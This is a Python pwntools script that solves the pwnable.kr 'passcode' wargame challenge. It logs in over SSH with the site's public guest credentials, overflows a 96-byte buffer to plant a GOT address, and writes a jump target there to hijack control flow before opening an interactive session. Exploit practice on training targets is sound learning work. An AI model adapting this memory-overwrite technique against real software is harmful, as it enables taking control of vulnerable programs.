#where to jump -> 0x0804928f
#in decimal -> 134517391
#where to write -> 0x0804c014
from pwn import *

ssh_con = ssh(
    host='pwnable.kr',
    user='passcode',
    password='guest',
    port=2222,
    timeout=10,
    cache=False
)
p = ssh_con.process('./passcode')

print("process started")
print(p.recv(timeout=2).decode(errors='ignore'))

# payload 1: overwrite pointer
payload = b"A"*96 + p32(0x0804c014)
p.sendline(payload)

print(p.recv(timeout=2).decode(errors='ignore'))

# payload 2: value to write (decimal form of 0x0804928f)
p.sendline(b"134517391")

p.interactive()

